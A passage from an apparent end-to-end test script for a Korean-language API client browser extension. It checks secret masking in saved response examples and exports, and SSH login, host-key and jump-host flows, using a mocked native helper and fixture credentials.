    const { normalizeRequest } = await import(chrome.runtime.getURL('js/model.js'));
    const { exportPostmanCollection } = await import(chrome.runtime.getURL('js/postman.js'));
    const env = app.createEnvironment('예제시험');
    env.variables = [{ id: 'rtv_0', key: 'host', value: base, enabled: true, description: '' }, { id: 'rtv_1', key: 'apiKey', value: '', enabled: true, description: '', secret: true }];
    vault.set('rtv_1', secret);
    app.store.changed('environments');
    app.setActiveEnv(env.id);
    const col = { id: 'col_rt', name: '예제 컬렉션', description: '', auth: { type: 'none' }, variables: [], items: [{ id: 'rt_item', type: 'request', name: '키 되돌림', request: normalizeRequest({ method: 'GET', url: '{{host}}/rt/echo?k={{apiKey}}&n=1' }) }] };
    app.store.state.collections.push(col);
    app.store.changed('collections');
    app.openItem('rt_item');
    await sleep(200);
    const tab = app.activeTab();
    await app.send(tab, { engine: 'browser' });
    await sleep(200);
    const rv = app.views.get(tab.id).response;
    const el = rv.el;
    const item = col.items[0];
    const out = {};
    const menuPick = async (text) => {
      const b = [...document.querySelectorAll('.menu .menu-item')].find((x) => x.textContent.includes(text));
      if (b) b.click();
      await sleep(200);
      return !!b;
    };
    const modalButton = async (labels, value) => {
      const m = document.querySelector('.modal');
      if (!m) return null;
      const title = (m.querySelector('.modal-title') || {}).textContent || '';
      const input = m.querySelector('input');
      const before = input ? input.value : null;
      if (input && value != null) input.value = value;
      const b = [...m.querySelectorAll('button')].find((x) => labels.includes(x.textContent.trim()));
      if (b) b.click();
      await sleep(200);
      return { title, before };
    };
    const save = el.querySelector('.resp-save');
    if (!save) return { noSave: true };
    save.click();
    await sleep(100);
    out.menu = await menuPick('예제로 저장');
    out.prompt = await modalButton(['저장'], '정상');
    out.n = (item.examples || []).length;
    if (!out.n) return out;
    const ex = item.examples[0];
    const hv = (n) => (ex.headers.find((x) => x.name.toLowerCase() === n) || {}).value;
    out.ex = { name: ex.name, body: ex.body, cookie: hv('set-cookie'), echo: hv('x-echo-key'), request: ex.request };
    out.toast = document.body.innerText.includes('가렸습니다');
    out.dirty = !!tab.dirty;
    el.querySelector('.resp-examples').click();
    await sleep(100);
    await menuPick('정상');
    out.banner = (el.querySelector('.ex-banner') || {}).textContent || '';
    out.exBody = (el.querySelector('.body-content pre') || {}).textContent || '';
    el.querySelector('.ex-close').click();
    await sleep(100);
    out.backBanner = !!el.querySelector('.ex-banner');
    tab.draft.url = '{{host}}/rt/echo?k={{apiKey}}&n=2';
    await app.send(tab, { engine: 'browser' });
    await sleep(200);
    rv.showExample(item.examples[0]);
    await sleep(100);
    el.querySelector('.ex-compare').click();
    await sleep(200);
    const sel = el.querySelector('select.rd-against');
    out.against = sel ? sel.selectedOptions[0].textContent : '';
    out.diffRows = [...el.querySelectorAll('.cmp-table tbody tr')].map((tr) => tr.textContent).join(' | ');
    out.diffLeak = el.innerText.includes(secret);
    rv.showExample(item.examples[0]);
    await sleep(100);
    el.querySelector('.ex-rename').click();
    await sleep(150);
    await modalButton(['확인', '바꾸기'], '바뀐 예제');
    out.renamed = item.examples[0].name;
    const backup = JSON.stringify(app.backupData());
    out.backup = { secret: backup.includes(secret), ex: backup.includes('바뀐 예제') };
    const pm = JSON.stringify(exportPostmanCollection(col));
    out.pm = { n: exportPostmanCollection(col).item[0].response.length, secret: pm.includes(secret), masked: pm.includes('••••••••') };
    await app.closeTab(tab.id, { force: true });
    app.openItem('rt_item');
    await sleep(200);
    const t2 = app.activeTab();
    const el2 = app.views.get(t2.id).response.el;
    out.chips = [...el2.querySelectorAll('.ex-chip')].map((b) => b.textContent);
    if (el2.querySelector('.ex-chip')) el2.querySelector('.ex-chip').click();
    await sleep(100);
    out.chipBanner = (el2.querySelector('.ex-banner') || {}).textContent || '';
    if (el2.querySelector('.ex-delete')) el2.querySelector('.ex-delete').click();
    await sleep(150);
    out.del = await modalButton(['지우기']);
    out.afterDelete = { n: (item.examples || []).length, banner: !!el2.querySelector('.ex-banner') };
    await app.store.flush();
    out.stored = JSON.stringify((await chrome.storage.local.get('collections')).collections).includes(secret);
    return out;
  }, BASE, RT_SECRET);
  assert(!r.noSave && r.menu && r.prompt && r.prompt.before === '200 OK', '저장 ▾ → 예제로 저장: ' + JSON.stringify(r));
  assert(r.n === 1 && r.ex.name === '정상', JSON.stringify(r));
  assert(r.ex.body.includes('••••••••') && !r.ex.body.includes(RT_SECRET) && r.ex.body.includes('1234567890123456789'), '본문: ' + r.ex.body);
  assert(r.ex.cookie === 'SID=••••••••; Path=/; HttpOnly' && r.ex.echo === '••••••••', JSON.stringify(r.ex));
  assert(r.ex.request && r.ex.request.url === '{{host}}/rt/echo?k={{apiKey}}&n=1', JSON.stringify(r.ex.request));
  assert(r.toast && !r.dirty, JSON.stringify({ toast: r.toast, dirty: r.dirty }));
  assert(/예제/.test(r.banner) && r.banner.includes('정상') && r.exBody.includes('••••••••') && !r.exBody.includes(RT_SECRET), '예제 보기: ' + r.banner + ' / ' + r.exBody);
  assert(!r.backBanner, '응답으로 돌아가도 예제 표시가 남음');
  assert(r.against.includes('정상') && r.diffRows.includes('$.n') && !r.diffRows.includes('$.key') && !r.diffLeak, '예제와 비교: ' + JSON.stringify({ against: r.against, rows: r.diffRows, leak: r.diffLeak }));
  assert(r.renamed === '바뀐 예제', '이름 바꾸기: ' + r.renamed);
  assert(!r.backup.secret && r.backup.ex && r.pm.n === 1 && !r.pm.secret && r.pm.masked, JSON.stringify({ backup: r.backup, pm: r.pm }));
  assert(r.chips.some((c) => c.includes('바뀐 예제')) && r.chipBanner.includes('바뀐 예제'), '빈 응답 화면의 예제: ' + JSON.stringify(r.chips) + ' / ' + r.chipBanner);
  assert(r.del && r.afterDelete.n === 0 && !r.afterDelete.banner && !r.stored, JSON.stringify({ del: r.del, after: r.afterDelete, stored: r.stored }));
});

await check('응답 도구: 저장하지 않은 요청은 예제보다 요청 저장을 먼저 묻고(취소하면 아무것도 안 생김) · 바이너리 응답은 예제로 저장하지 않음', async () => {
  const r = await ev(page, async (base) => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const tab = app.newRequestTab({ url: base + '/rt/items' }, '응답 도구 저장 안 함');
    await sleep(200);
    await app.send(tab, { engine: 'browser' });
    await sleep(200);
    const rv = app.views.get(tab.id).response;
    if (!rv.saveAsExample) return { missing: true };
    const before = JSON.stringify(app.store.state.collections);
    const p = rv.saveAsExample();
    await sleep(250);
    const m = document.querySelector('.modal');
    const out = { title: m ? (m.querySelector('.modal-title') || {}).textContent : '' };
    if (m) [...m.querySelectorAll('button')].find((b) => b.textContent.trim() === '취소').click();
    await p;
    await sleep(100);
    out.same = JSON.stringify(app.store.state.collections) === before;
    out.itemId = tab.itemId || null;
    out.modal = !!document.querySelector('.modal');
    tab.draft.url = base + '/rt/png';
    await app.send(tab, { engine: 'browser' });
    await sleep(200);
    await rv.saveAsExample();
    await sleep(150);
    out.binModal = !!document.querySelector('.modal');
    out.binToast = /바이너리/.test(document.body.innerText);
    return out;
  }, BASE);
  assert(!r.missing, 'saveAsExample 이 없음');
  assert(/먼저 저장/.test(r.title), '확인창 제목: ' + r.title);
  assert(r.same && !r.itemId && !r.modal, JSON.stringify(r));
  assert(!r.binModal && r.binToast, '바이너리: ' + JSON.stringify(r));
});

/* ---------------- SSH 확장 (실제 도우미 없이, 화면과 확장 쪽 흐름) ---------------- */
await check('SSH 확장: 환경 화면 — 로그인 방식(비밀번호·키 파일)·키 경로 안내·비밀번호 기억하지 않기, 서버 질문 받기는 켤 때 경고(취소하면 꺼진 채)', async () => {
  const r = await ev(page, async () => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((res) => setTimeout(res, ms));
    const env = app.createEnvironment('SSH확장');
    env.ssh = { enabled: true, host: '10.0.0.7', port: 22, user: 'deploy' };
    app.openEnvironment(env.id);
    await sleep(300);
    const tab = app.tabs.find((t) => t.type === 'environment' && t.refId === env.id);
    const el = () => app.views.get(tab.id).el;
    const labels = () => [...el().querySelectorAll('.ssh-sec .ssh-field .field-label')].map((x) => x.textContent.trim());
    const radio = (v) => [...el().querySelectorAll('.ssh-auth input[type=radio]')].find((x) => x.value === v);
    const out = { first: labels(), kbdDefault: el().querySelector('.ssh-kbd input').checked };
    radio('key').click();
    await sleep(200);
    out.afterKey = labels();
    out.auth = env.ssh.auth;
    const keyIn = () => [...el().querySelectorAll('.ssh-field')].find((f) => f.textContent.includes('키 파일')).querySelector('input');
    keyIn().value = '\\\\srv\\share\\id_rsa';
    keyIn().dispatchEvent(new Event('input', { bubbles: true }));
    await sleep(50);
    out.uncHint = el().querySelector('.ssh-keyhint').textContent;
    keyIn().value = 'C:\\Users\\hong\\.ssh\\id_ed25519';
    keyIn().dispatchEvent(new Event('input', { bubbles: true }));
    await sleep(50);
    out.okHint = el().querySelector('.ssh-keyhint').textContent;
    out.keyPath = env.ssh.keyPath;
    radio('password').click();
    await sleep(200);
    [...el().querySelectorAll('.ssh-legacy')].find((l) => l.textContent.includes('비밀번호 기억하지 않기')).querySelector('input').click();
    await sleep(200);
    out.remember = env.ssh.rememberPassword;
    out.pwDisabled = el().querySelector('.ssh-pw input[type=password]').disabled;
    el().querySelector('.ssh-kbd input').click();
    await sleep(250);
    const dlg1 = [...document.querySelectorAll('.modal')].pop();
    out.warn = dlg1 ? dlg1.innerText : '';
    [...dlg1.querySelectorAll('button')].find((b) => b.textContent.trim() === '취소').click();
    await sleep(250);
    out.afterCancel = { checked: el().querySelector('.ssh-kbd input').checked, saved: env.ssh.kbdInteractive };
    el().querySelector('.ssh-kbd input').click();
    await sleep(250);
    const dlg2 = [...document.querySelectorAll('.modal')].pop();
    [...dlg2.querySelectorAll('button')].find((b) => b.textContent.trim() === '켜기').click();
    await sleep(250);
    out.afterOk = env.ssh.kbdInteractive;
    await app.store.flush();
    const st = await chrome.storage.local.get('environments');
    out.stored = st.environments.find((e) => e.id === env.id).ssh;
    return out;
  });
  assert(r.first.includes('비밀번호') && !r.first.includes('키 파일') && r.kbdDefault === false, JSON.stringify(r.first));
  assert(r.afterKey.includes('키 파일') && !r.afterKey.includes('비밀번호') && r.auth === 'key', JSON.stringify(r.afterKey));
  assert(/네트워크 경로/.test(r.uncHint) && r.okHint === '' && r.keyPath === 'C:\\Users\\hong\\.ssh\\id_ed25519', JSON.stringify(r));
  assert(r.remember === false && r.pwDisabled === true, `기억하지 않기 ${r.remember} · 칸 꺼짐 ${r.pwDisabled}`);
  assert(/cmd\.exe/.test(r.warn) && /회사가 관리하는 서버/.test(r.warn), r.warn);
  assert(r.afterCancel.checked === false && r.afterCancel.saved === false && r.afterOk === true, JSON.stringify(r));
  assert(r.stored.auth === 'password' && r.stored.keyPath === 'C:\\Users\\hong\\.ssh\\id_ed25519' && r.stored.kbdInteractive === true && r.stored.rememberPassword === false, JSON.stringify(r.stored));
});

await check('SSH 확장: [키 확인] — 암호가 걸린 키는 지문과 "보낼 때 키 암호를 묻습니다", 옛 도우미(2.0.0)면 키 파일 로그인을 지원하지 않는다며 설치 안내', async () => {
  await fakeHelper(page, { version: '2.1.0', features: ['kbdOptIn', 'key', 'prompt'], encrypted: true, fingerprint: '256 SHA256:e2eKEY hong@pc (ED25519)' });
  try {
    const r = await ev(page, async () => {
      const app = window.csApp;
      const sleep = (ms) => new Promise((res) => setTimeout(res, ms));
      const keep = app.ui.helperStatus;
      try {
        app.ui.helperStatus = async () => ({ ok: true, hostVersion: '2.1.0', features: ['kbdOptIn', 'key', 'prompt'] });
        const env = app.createEnvironment('키확인');
        env.ssh = { enabled: true, host: '10.0.0.8', port: 22, user: 'deploy', auth: 'key', keyPath: 'C:\\Users\\hong\\.ssh\\id_ed25519' };
        app.openEnvironment(env.id);
        await sleep(300);
        const tab = app.tabs.find((t) => t.type === 'environment' && t.refId === env.id);
        const el = app.views.get(tab.id).el;
        const btn = [...el.querySelectorAll('.ssh-pw button')].find((b) => b.textContent.includes('키 확인'));
        btn.click();
        await sleep(400);
        const ok = el.querySelectorAll('.ssh-status')[0].innerText;
        const asked = window.__fakeSent.filter((m) => m.type === 'sshKeyInfo').map((m) => m.ssh);
        app.ui.helperStatus = async () => ({ ok: true, hostVersion: '2.0.0', features: [] });
        btn.click();
        await sleep(300);
        const old = el.querySelectorAll('.ssh-status')[0];
        return { ok, asked, oldText: old.innerText, oldBtn: [...old.querySelectorAll('button')].some((b) => b.textContent.includes('도우미 설치')) };
      } finally {
        app.ui.helperStatus = keep;
      }
    });
    assert(/암호가 걸린 키/.test(r.ok) && /SHA256:e2eKEY/.test(r.ok), r.ok);
    assert(r.asked.length === 1 && r.asked[0].keyPath === 'C:\\Users\\hong\\.ssh\\id_ed25519' && !('keyPassphrase' in r.asked[0]), JSON.stringify(r.asked));
    assert(/키 파일 로그인을 지원하지 않습니다/.test(r.oldText) && r.oldBtn, r.oldText);
  } finally {
    await restoreHelper(page);
  }
});

await check('SSH 확장: 서버 질문 — 연결 테스트 중 서버가 물으면 창에 글자 그대로 보이고(꺾쇠도 글자), 입력한 답을 도우미로 돌려줌', async () => {
  await fakeHelper(page, { version: '2.1.0', features: ['kbdOptIn', 'key', 'prompt'], prompt: '(deploy@10.0.0.7) <b>OTP</b> 인증번호: ' });
  try {
    const r = await ev(page, async () => {
      const app = window.csApp;
      const sleep = (ms) => new Promise((res) => setTimeout(res, ms));
      const keep = app.ui.helperStatus;
      try {
        app.ui.helperStatus = async () => ({ ok: true, hostVersion: '2.1.0', features: ['kbdOptIn', 'key', 'prompt'] });
        const env = app.createEnvironment('OTP');
        env.ssh = { enabled: true, host: '10.0.0.7', port: 22, user: 'deploy', kbdInteractive: true };
        app.rememberSshSecret(env, { password: 'pw-e2e' });
        const p = app.testSshFor(env);
        let dlg = null;
        for (let i = 0; i < 40 && !dlg; i++) {
          await sleep(100);
          dlg = [...document.querySelectorAll('.modal')].find((m) => m.innerText.includes('SSH 서버가 묻습니다'));
        }
        if (!dlg) return { noDialog: true, sent: window.__fakeSent.map((m) => m.type) };
        const shown = dlg.querySelector('.ask-prompt-text').textContent;
        const bold = !!dlg.querySelector('.ask-prompt-text b');
        dlg.querySelector('input[aria-label="답"]').value = '135790';
        [...dlg.querySelectorAll('button')].find((b) => b.textContent.trim() === '보내기').click();
        const res = await p;
        return { shown, bold, ok: !!(res && res.ok), answer: window.__fakeAnswer, test: window.__fakeSent.find((m) => m.type === 'sshTest') };
      } finally {
        app.ui.helperStatus = keep;
      }
    });
    assert(!r.noDialog, '질문 창이 뜨지 않음: ' + JSON.stringify(r.sent));
    assert(r.shown === '(deploy@10.0.0.7) <b>OTP</b> 인증번호:' && r.bold === false, JSON.stringify(r));
    assert(r.ok === true, '연결 테스트 실패');
    assert(r.answer && Buffer.from(r.answer.answerB64, 'base64').toString() === '135790' && r.answer.n === 1, JSON.stringify(r.answer));
    assert(r.test.ssh.kbdInteractive === true && r.test.ssh.password === 'pw-e2e', JSON.stringify(r.test.ssh));
  } finally {
    await restoreHelper(page);
  }
});

await check('SSH 확장: 백업 복원 확인창의 SSH 환경 줄에 키 파일과 서버 질문 켬', async () => {
  const backup = { app: 'ssoda', version: 1, data: { environments: [{ id: 'e9', name: '운영9', variables: [], ssh: { enabled: true, host: '10.0.0.9', port: 22, user: 'app', auth: 'key', keyPath: 'C:\\k\\id', kbdInteractive: true } }], settings: {} } };
  const out = await ev(page, async (text) => {
    document.querySelector('.topbar button[title^="가져오기"]').click();
    await new Promise((res) => setTimeout(res, 300));
    document.querySelector('textarea.import-ta').value = text;
    [...document.querySelectorAll('.modal button')].find((b) => b.textContent.trim() === '가져오기').click();
    await new Promise((res) => setTimeout(res, 400));
    const dlg = [...document.querySelectorAll('.modal')].pop();
    const t = dlg.innerText;
    [...dlg.querySelectorAll('button')].find((b) => b.textContent.trim() === '취소').click();
    await new Promise((res) => setTimeout(res, 200));
    document.querySelectorAll('.modal-backdrop').forEach((b) => b.querySelector('.modal-x') && b.querySelector('.modal-x').click());
    return t;
  }, JSON.stringify(backup));
  assert(/app@10\.0\.0\.9:22 · 키 파일 C:\\k\\id · 서버 질문 켬/.test(out), out.slice(0, 300));
});

/* ---------------- SSH 확장 ④ 중계 서버(점프 호스트) — 실제 도우미 없이 ---------------- */
// 중계 서버 시험용 가짜 도우미: 연결 테스트는 중계 서버 지문 모름 → 대상 서버 지문 모름 → 성공 순서로 답한다
async function fakeJumpHelper(pg, { features = ['kbdOptIn', 'key', 'prompt', 'jump'] } = {}) {
  await ev(pg, async (feats) => {
    const runner = await import(chrome.runtime.getURL('js/curl-runner.js'));
    runner.closeHelperSession();
    window.__fakeSent = [];
    window.__fakeTests = 0;
    const b64 = (s) => btoa(unescape(encodeURIComponent(s)));
    chrome.runtime.connectNative = () => {
      const ls = [];
      return {
        onMessage: { addListener: (f) => ls.push(f), removeListener() {} },
        onDisconnect: { addListener() {}, removeListener() {} },
        postMessage(m) {
          window.__fakeSent.push(JSON.parse(JSON.stringify(m)));
          const reply = (x) => setTimeout(() => ls.forEach((f) => f(x)), 0);
          if (m.type === 'ping') {
            reply({ type: 'pong', session: !!m.session, hostVersion: '2.1.0', platform: 'windows', features: feats, curlB64: '', pathB64: '', sshB64: '', sshPathB64: '' });
          } else if (m.type === 'sshTest') {
            window.__fakeTests += 1;
            const n = window.__fakeTests;
            if (n === 1) reply({ type: 'sshError', id: m.id, exitCode: 255, messageB64: b64('No ED25519 host key is known for bastion and you have requested strict checking.\r\nHost key verification failed.\r\nkex_exchange_identification: Connection closed by remote host\r\n'), pathB64: '' });
            else if (n === 2) reply({ type: 'sshError', id: m.id, exitCode: 255, messageB64: b64('No ED25519 host key is known for 10.0.0.5 and you have requested strict checking.\r\nHost key verification failed.\r\n'), pathB64: '' });
            else reply({ type: 'sshOk', id: m.id, connectMs: 1500, logB64: '', fingerprintB64: b64('256 SHA256:tgtE2E 10.0.0.5 (ED25519)'), jumpFingerprintB64: b64('256 SHA256:jmpE2E bastion (ED25519)'), pathB64: '' });
          } else if (m.type === 'sshScan') {
            const via = !!m.ssh.jump;
            reply({ type: 'sshScanned', id: m.id,
              keysB64: b64(via ? '10.0.0.5 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFtgt' : 'bastion ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFjmp'),
              fingerprintsB64: b64(via ? '256 SHA256:tgtE2E 10.0.0.5 (ED25519)' : '256 SHA256:jmpE2E bastion (ED25519)'), errB64: '' });
          } else if (m.type === 'sshTrust') {
            reply({ type: 'sshTrusted', id: m.id, added: 1 });
          } else if (m.type === 'sshForget') {
            reply({ type: 'sshForgot', id: m.id, removed: 1 });
          }
        },
        disconnect() {},
      };
    };
  }, features);
}

await check('SSH 확장 ④: 환경 화면 — 중계 서버 거치기를 켜면 주소·포트·사용자·로그인 방식 칸, 대상 서버와 같으면 안내, 키 파일로 바꾸면 키 칸·키 확인', async () => {
  const r = await ev(page, async () => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((res) => setTimeout(res, ms));
    const env = app.createEnvironment('중계화면');
    env.ssh = { enabled: true, host: '10.0.0.5', port: 22, user: 'deploy' };
    app.openEnvironment(env.id);
    await sleep(300);
    const tab = app.tabs.find((t) => t.type === 'environment' && t.refId === env.id);
    const el = () => app.views.get(tab.id).el;
    const out = { before: !!el().querySelector('.ssh-jump'), onText: (el().querySelector('.ssh-jump-on') || {}).innerText || '' };
    el().querySelector('.ssh-jump-on input').click();
    await sleep(250);
    const box = () => el().querySelector('.ssh-jump');
    out.labels = [...box().querySelectorAll('.ssh-field .field-label')].map((x) => x.textContent.trim());
    const input = (label) => [...box().querySelectorAll('.ssh-field')].find((f) => f.querySelector('.field-label').textContent.trim() === label).querySelector('input');
    const type = async (label, v) => {
      const i = input(label);
      i.value = v;
      i.dispatchEvent(new Event('input', { bubbles: true }));
      await sleep(50);
    };
    await type('중계 서버 주소', '10.0.0.5');
    await type('사용자', 'deploy');
    out.same = box().querySelector('.ssh-jump-problem').textContent;
    await type('중계 서버 주소', 'bastion.corp');
    await type('사용자', 'hong');
    await type('포트', '2222');
    out.ok = box().querySelector('.ssh-jump-problem').textContent;
    out.pwDisabled = input('비밀번호').disabled;
    [...box().querySelectorAll('.ssh-auth input[type=radio]')].find((x) => x.value === 'key').click();
    await sleep(250);
    out.keyLabels = [...box().querySelectorAll('.ssh-field .field-label')].map((x) => x.textContent.trim());
    out.keyBtn = [...box().querySelectorAll('button')].some((b) => b.textContent.includes('키 확인'));
    await type('키 파일', '\\\\srv\\share\\jump_id');
    out.unc = box().querySelector('.ssh-jump-problem').textContent;
    await type('키 파일', 'C:\\Users\\hong\\.ssh\\jump_id');
    out.saved = JSON.parse(JSON.stringify(env.ssh.jump));
    await app.store.flush();
    const st = await chrome.storage.local.get('environments');
    out.stored = st.environments.find((e) => e.id === env.id).ssh.jump;
    return out;
  });
  assert(!r.before && /중계 서버\(점프 호스트\) 거치기/.test(r.onText) && /게이트웨이는 지원하지 않습니다/.test(r.onText), JSON.stringify(r));
  assert(['중계 서버 주소', '포트', '사용자', '비밀번호'].every((l) => r.labels.includes(l)), JSON.stringify(r.labels));
  assert(/대상 서버와 같습니다/.test(r.same) && r.ok === '' && r.pwDisabled === false, JSON.stringify(r));
  assert(r.keyLabels.includes('키 파일') && !r.keyLabels.includes('비밀번호') && r.keyBtn, JSON.stringify(r.keyLabels));
  assert(/네트워크 경로/.test(r.unc), r.unc);
  const want = { enabled: true, host: 'bastion.corp', port: 2222, user: 'hong', auth: 'key', keyPath: 'C:\\Users\\hong\\.ssh\\jump_id', legacy: false };
  assert(JSON.stringify(r.saved) === JSON.stringify(want), JSON.stringify(r.saved));
  assert(r.stored.enabled === true && r.stored.host === 'bastion.corp' && r.stored.port === 2222 && r.stored.auth === 'key', JSON.stringify(r.stored));
});

await check('SSH 확장 ④: 처음 접속 — 비밀번호는 중계 서버 것부터 묻고, 지문은 중계 서버 → 대상 서버(중계를 거쳐) 차례로 확인한 뒤 성공', async () => {
  await fakeJumpHelper(page);
  try {
    const r = await ev(page, async () => {
      const app = window.csApp;
      const sleep = (ms) => new Promise((res) => setTimeout(res, ms));
      const keep = app.ui.helperStatus;
      try {
        app.ui.helperStatus = async () => ({ ok: true, hostVersion: '2.1.0', platform: 'windows', features: ['kbdOptIn', 'key', 'prompt', 'jump'] });
        const env = app.createEnvironment('중계흐름');
        env.ssh = { enabled: true, host: '10.0.0.5', port: 22, user: 'deploy', jump: { enabled: true, host: 'bastion', port: 22, user: 'hong' } };
        let res = null;
        app.testSshFor(env).then((x) => (res = x), (e) => (res = { thrown: e.message }));
        const dialogs = [];
        for (let i = 0; i < 150 && !res; i++) {
          await sleep(100);
          const dlg = [...document.querySelectorAll('.modal')].pop();
          if (!dlg) continue;
          const title = dlg.querySelector('.modal-title').textContent.trim();
          const sub = (dlg.querySelector('.modal-sub') || {}).textContent || '';
          if (/비밀번호$/.test(title)) {
            dialogs.push(`${title} | ${sub}`);
            dlg.querySelector('input[type=password]').value = title.startsWith('중계') ? 'jpw-e2e' : 'tpw-e2e';
            [...dlg.querySelectorAll('button')].find((b) => b.textContent.trim() === '연결').click();
          } else if (/처음 접속하는/.test(title)) {
            dialogs.push(`${title} | ${sub} | ${dlg.querySelector('.hostkey-list').innerText.trim()} | ${/중계 서버 hong@bastion:22 를 거쳐/.test(dlg.innerText) ? 'via' : '-'}`);
            [...dlg.querySelectorAll('button')].find((b) => b.textContent.includes('지문이 같습니다')).click();
          }
        }
        const sent = window.__fakeSent;
        return {
          res, dialogs,
          tests: sent.filter((m) => m.type === 'sshTest').map((m) => ({ pw: m.ssh.password, jpw: m.ssh.jump && m.ssh.jump.password, jhost: m.ssh.jump && m.ssh.jump.host })),
          scans: sent.filter((m) => m.type === 'sshScan').map((m) => `${m.ssh.host}${m.ssh.jump ? ' via ' + m.ssh.jump.host : ''}`),
          trusts: sent.filter((m) => m.type === 'sshTrust').map((m) => `${m.ssh.host}: ${m.keys.split(' ')[0]}`),
          remembered: Object.keys(app.sshSecret(env) || {}).filter((k) => /assword|assphrase/.test(k)).sort(),
        };
      } finally {
        app.ui.helperStatus = keep;
      }
    });
    assert(r.res && r.res.ok === true, '연결 테스트 결과: ' + JSON.stringify(r.res) + ' 창: ' + JSON.stringify(r.dialogs));
    assert(r.res.jumpFingerprint === '256 SHA256:jmpE2E bastion (ED25519)', JSON.stringify(r.res));
    assert(r.dialogs.length === 4, JSON.stringify(r.dialogs));
    assert(/^중계 서버 비밀번호 \| .*중계 hong@bastion:22/.test(r.dialogs[0]) && /^SSH 비밀번호 \| .*deploy@10\.0\.0\.5:22/.test(r.dialogs[1]), JSON.stringify(r.dialogs));
    assert(/^처음 접속하는 중계 서버 \| .*중계 hong@bastion:22 \| 256 SHA256:jmpE2E/.test(r.dialogs[2]) && r.dialogs[2].endsWith('| -'), r.dialogs[2]);
    assert(/^처음 접속하는 SSH 서버 \| .*deploy@10\.0\.0\.5:22 \| 256 SHA256:tgtE2E/.test(r.dialogs[3]) && r.dialogs[3].endsWith('| via'), r.dialogs[3]);
    assert(JSON.stringify(r.scans) === JSON.stringify(['bastion', '10.0.0.5 via bastion']), JSON.stringify(r.scans));
    assert(JSON.stringify(r.trusts) === JSON.stringify(['bastion: bastion', '10.0.0.5: 10.0.0.5']), JSON.stringify(r.trusts));
    assert(r.tests.length === 3 && r.tests.every((t) => t.pw === 'tpw-e2e' && t.jpw === 'jpw-e2e' && t.jhost === 'bastion'), JSON.stringify(r.tests));
    assert(JSON.stringify(r.remembered) === JSON.stringify(['jumpPassword', 'password']), JSON.stringify(r.remembered));
  } finally {
    await restoreHelper(page);
  }
});

await check('SSH 확장 ④: 중계 서버 로그인 실패는 중계 서버 비밀번호만 잊음 · jump 기능이 없는 도우미는 설치 안내, macOS 도우미는 "아직 Windows 만"', async () => {
  const r = await ev(page, async () => {
    const app = window.csApp;
    const keep = app.ui.helperStatus;
    try {
      const env = app.createEnvironment('중계실패');
      env.ssh = { enabled: true, host: '10.0.0.5', port: 22, user: 'deploy', jump: { enabled: true, host: 'bastion', port: 22, user: 'hong' } };
      app.rememberSshSecret(env, { password: 'tpw', jumpPassword: 'jpw' });
      app.forgetSshSecret(env.id, 'jump');
      const afterJump = Object.keys(app.sshSecret(env) || {}).filter((k) => /assword/.test(k));
      // 중계 서버를 바꾸면 기억한 비밀은 쓰지 않음
      env.ssh.jump.host = 'bastion2';
      const out = { afterJump, afterChange: app.sshSecret(env) };
      app.ui.helperStatus = async () => ({ ok: true, hostVersion: '2.1.0', platform: 'windows', features: ['kbdOptIn', 'key', 'prompt'] });
      try {
        await app.ensureSshHelper({ host: 'h', user: 'u', jump: { enabled: true, host: 'b', user: 'j' } });
      } catch (e) {
        out.old = { code: e.code, message: e.message, hint: e.hint };
      }
      app.ui.helperStatus = async () => ({ ok: true, hostVersion: '2.1.0', platform: 'darwin', features: ['kbdOptIn', 'key'] });
      try {
        await app.ensureSshHelper({ host: 'h', user: 'u', jump: { enabled: true, host: 'b', user: 'j' } });
      } catch (e) {
        out.mac = { code: e.code, message: e.message, hint: e.hint };
      }
      return out;
    } finally {
      app.ui.helperStatus = keep;
    }
  });
  assert(JSON.stringify(r.afterJump) === JSON.stringify(['password']), JSON.stringify(r));
  assert(r.afterChange === null, '중계 서버가 바뀌면 기억한 비밀을 버림: ' + JSON.stringify(r.afterChange));
  assert(r.old && r.old.code === 'HOST_OUTDATED' && /중계 서버\(점프 호스트\)를 지원하지 않습니다/.test(r.old.message), JSON.stringify(r.old));
  assert(r.mac && r.mac.code === 'SSH_JUMP_UNSUPPORTED' && /Windows 도우미에서만/.test(r.mac.hint), JSON.stringify(r.mac));
});

await check('앱 탭을 하나 더 열면 먼저 열린 탭은 저장을 멈추고 안내를 띄움', async () => {
  await ev(page, async () => {
    window.csApp.store.state.globals.variables.push({ id: 'g1', key: 'before', value: '1', enabled: true, description: '' });
    window.csApp.store.changed('globals');
    await window.csApp.store.flush();
    // 아직 저장되지 않은 변경(디바운스 대기 중)을 만든다: 자동 저장을 멈추고 pending 에만 올린다
    window.csApp.store._flush = () => {};
    window.csApp.store.state.globals.variables.push({ id: 'g0', key: 'unsaved-in-old-tab', value: '1', enabled: true, description: '' });
    window.csApp.store.changed('globals');
  });
  const page2 = await openPage(APP);
  await waitApp(page2);
  await sleep(500);
  const first = await ev(page, async () => {
    const blocked = !!document.querySelector('.instance-block');
    window.csApp.store.state.globals.variables.push({ id: 'g2', key: 'from-old-tab', value: 'x', enabled: true, description: '' });
    window.csApp.store.changed('globals');
    await window.csApp.store.flush();
    return { blocked, suspended: !!window.csApp.store.suspended, text: (document.querySelector('.instance-block') || {}).innerText || '' };
  });
  const stored = await ev(page2, async () => {
    const d = await chrome.storage.local.get('globals');
    return { keys: d.globals.variables.map((v) => v.key), loaded: window.csApp.store.state.globals.variables.map((v) => v.key), suspended: !!window.csApp.store.suspended };
  });
  await send('Target.closeTarget', { targetId: page2.targetId });
  assert(first.blocked && first.suspended, JSON.stringify(first));
  assert(!stored.keys.includes('from-old-tab') && stored.keys.includes('before') && !stored.suspended, JSON.stringify(stored));
  // 새 탭은 먼저 열린 탭이 마지막 변경을 저장한 뒤에 데이터를 읽었어야 한다
  assert(stored.loaded.includes('unsaved-in-old-tab'), '새 탭이 이전 탭의 마지막 변경 없이 열림: ' + JSON.stringify(stored.loaded));
  return first.text.split('\n')[0];
});

for (const res of hanging) try { res.destroy(); } catch (e) { /* */ }
server.close();
try { await send('Browser.close'); } catch (e) { /* */ }
chrome.kill();
await sleep(500);
// Chromium 이 늦게 끝나 프로필 파일을 쥐고 있으면(Windows EPERM) 잠시 뒤 다시 지운다. 못 지워도 결과는 그대로 알린다
try {
  fs.rmSync(PROFILE, { recursive: true, force: true, maxRetries: 10, retryDelay: 300 });
